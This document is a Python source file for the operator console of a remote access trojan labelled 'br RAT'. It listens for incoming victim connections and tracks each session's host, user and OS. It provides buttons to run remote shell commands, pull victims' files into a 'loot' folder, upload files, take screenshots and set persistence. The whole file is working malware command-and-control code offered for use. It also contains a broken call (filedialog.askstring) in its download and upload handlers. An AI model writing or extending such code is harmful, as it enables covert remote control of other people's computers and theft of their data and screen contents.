import os
import socket
import threading
import time
import tkinter as tk
from tkinter import ttk, filedialog, messagebox, scrolledtext

from common import send_msg, recv_msg

CHUNK = 64 * 1024
LOOT = "loot"


class Session:
    def __init__(self, conn, addr, on_event):
        self.conn = conn
        self.addr = addr
        self.lock = threading.Lock()
        self.alive = True
        self.on_event = on_event
        self.pending = None
        self.info = {}
        threading.Thread(target=self._recv_loop, daemon=True).start()

    def send(self, obj, payload=b""):
        with self.lock:
            send_msg(self.conn, obj, payload)

    def _recv_loop(self):
        while self.alive:
            try:
                m, p = recv_msg(self.conn)
            except Exception:
                self.alive = False
                self.on_event("closed", self, None)
                break
            self._dispatch(m, p)

    def _dispatch(self, m, p):
        t = m.get("type")
        if t == "hello":
            self.info = m
            self.on_event("hello", self, m)
        elif t == "cmd_out":
            self.on_event("output", self, m["out"])
        elif t == "info":
            self.on_event("info", self, m["msg"])
        elif t == "error":
            self.on_event("error", self, m["msg"])
        elif t == "file_begin":
            os.makedirs(LOOT, exist_ok=True)
            self.pending = {"name": m["name"], "remaining": m["size"],
                            "fh": open(os.path.join(LOOT, m["name"]), "wb")}
            self.on_event("info", self, f"[<] receiving {m['name']} ({m['size']} b)")
        elif t == "file_end":
            if self.pending:
                self.pending["fh"].close()
                self.on_event("info", self, f"[<] loot/{self.pending['name']}")
                self.pending = None
        elif t == "upload_done":
            self.on_event("info", self, f"[>] {m['path']} ({m['size']} b)")
        elif t == "screenshot":
            os.makedirs(LOOT, exist_ok=True)
            path = os.path.join(LOOT, f"screen_{int(time.time())}.png")
            with open(path, "wb") as f:
                f.write(p)
            self.on_event("info", self, f"[<] screenshot {path}")
        elif t == "raw" and self.pending:
            self.pending["fh"].write(p)
            self.pending["remaining"] -= len(p)

    # commands
    def cmd(self, s): self.send({"type": "cmd", "cmd": s})
    def download(self, path): self.send({"type": "download", "path": path})
    def upload(self, local, remote):
        size = os.path.getsize(local)
        self.send({"type": "upload", "path": remote, "size": size})
        with open(local, "rb") as f:
            while True:
                c = f.read(CHUNK)
                if not c: break
                self.conn.sendall(c)
    def screenshot(self): self.send({"type": "screenshot"})
    def persist(self): self.send({"type": "persist"})
    def kill(self):
        self.send({"type": "kill"})
        self.alive = False


class App(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title("br RAT — Operator")
        self.geometry("1000x640")

        self.sessions = []
        self.current = None
        self.listen_host = tk.StringVar(value="0.0.0.0")
        self.listen_port = tk.StringVar(value="4444")

        self._build_ui()
        self.protocol("WM_DELETE_WINDOW", self._on_close)

    def _build_ui(self):
        top = ttk.Frame(self, padding=6)
        top.pack(fill="x")
        ttk.Label(top, text="Bind:").pack(side="left")
        ttk.Entry(top, textvariable=self.listen_host, width=12).pack(side="left", padx=2)
        ttk.Entry(top, textvariable=self.listen_port, width=6).pack(side="left", padx=2)
        ttk.Button(top, text="Listen", command=self._listen).pack(side="left", padx=4)

        main = ttk.PanedWindow(self, orient="horizontal")
        main.pack(fill="both", expand=True, padx=6, pady=6)

        left = ttk.Frame(main)
        ttk.Label(left, text="Sessions").pack(anchor="w")
        self.sess_list = tk.Listbox(left, exportselection=False)
        self.sess_list.pack(fill="both", expand=True)
        self.sess_list.bind("<<ListboxSelect>>", self._select)
        main.add(left, weight=1)

        right = ttk.Frame(main)
        self.console = scrolledtext.ScrolledText(right, state="disabled",
                                                 font=("Consolas", 9))
        self.console.pack(fill="both", expand=True)

        cmdrow = ttk.Frame(right)
        cmdrow.pack(fill="x", pady=4)
        self.cmd_var = tk.StringVar()
        e = ttk.Entry(cmdrow, textvariable=self.cmd_var)
        e.pack(side="left", fill="x", expand=True)
        e.bind("<Return>", lambda _: self._send_cmd())
        ttk.Button(cmdrow, text="Send", command=self._send_cmd).pack(side="left", padx=2)

        btnrow = ttk.Frame(right)
        btnrow.pack(fill="x")
        ttk.Button(btnrow, text="Download", command=self._dl).pack(side="left", padx=2)
        ttk.Button(btnrow, text="Upload", command=self._ul).pack(side="left", padx=2)
        ttk.Button(btnrow, text="Screenshot", command=self._shot).pack(side="left", padx=2)
        ttk.Button(btnrow, text="Persist", command=self._persist).pack(side="left", padx=2)
        ttk.Button(btnrow, text="Kill", command=self._kill).pack(side="left", padx=2)
        main.add(right, weight=4)

    # ---- logging ----
    def log(self, msg):
        self.console.configure(state="normal")
        self.console.insert("end", f"{time.strftime('%H:%M:%S')} {msg}\n")
        self.console.see("end")
        self.console.configure(state="disabled")

    # ---- listener ----
    def _listen(self):
        try:
            srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            srv.bind((self.listen_host.get(), int(self.listen_port.get())))
            srv.listen(8)
        except Exception as e:
            messagebox.showerror("listen", str(e))
            return
        self.log(f"[*] listening on {self.listen_host.get()}:{self.listen_port.get()}")
        threading.Thread(target=self._accept_loop, args=(srv,), daemon=True).start()

    def _accept_loop(self, srv):
        while True:
            try:
                conn, addr = srv.accept()
            except Exception:
                return
            self.log(f"[+] {addr}")
            s = Session(conn, addr, self._on_event)
            self.sessions.append(s)
            self.after(0, self._refresh_sessions)

    def _on_event(self, kind, sess, data):
        if kind == "hello":
            self.after(0, self._refresh_sessions)
            self.after(0, lambda: self.log(
                f"[+] {sess.addr} {data.get('host')}\\{data.get('user')} os={data.get('os')}"))
        elif kind == "closed":
            self.after(0, self._refresh_sessions)
            self.after(0, lambda: self.log(f"[-] {sess.addr} disconnected"))
        else:
            self.after(0, lambda: self.log(str(data)))

    def _refresh_sessions(self):
        self.sess_list.delete(0, "end")
        for i, s in enumerate(self.sessions):
            tag = (s.info.get("host") or "?") + "\\" + (s.info.get("user") or "?")
            self.sess_list.insert("end", f"[{i}] {s.addr[0]}:{s.addr[1]} {tag} "
                                          f"{'alive' if s.alive else 'dead'}")

    def _select(self, _):
        sel = self.sess_list.curselection()
        if not sel:
            return
        self.current = self.sessions[sel[0]]
        self.log(f"[*] current = {self.current.addr}")

    # ---- actions ----
    def _need(self):
        if not self.current or not self.current.alive:
            messagebox.showinfo("session", "select an alive session")
            return False
        return True

    def _send_cmd(self):
        if not self._need(): return
        c = self.cmd_var.get()
        if not c: return
        self.log(f"$ {c}")
        self.current.cmd(c)
        self.cmd_var.set("")

    def _dl(self):
        if not self._need(): return
        p = filedialog.askstring("download", "remote path:")
        if p: self.current.download(p)

    def _ul(self):
        if not self._need(): return
        local = filedialog.askopenfilename()
        if not local: return
        remote = filedialog.askstring("upload", "remote path:")
        if not remote: return
        self.current.upload(local, remote)

    def _shot(self):
        if self._need(): self.current.screenshot()

    def _persist(self):
        if self._need(): self.current.persist()

    def _kill(self):
        if not self._need(): return
        if messagebox.askyesno("kill", "kill session?"):
            self.current.kill()

    def _on_close(self):
        for s in self.sessions:
            try: s.conn.close()
            except: pass
        self.destroy()


if __name__ == "__main__":
    App().mainloop()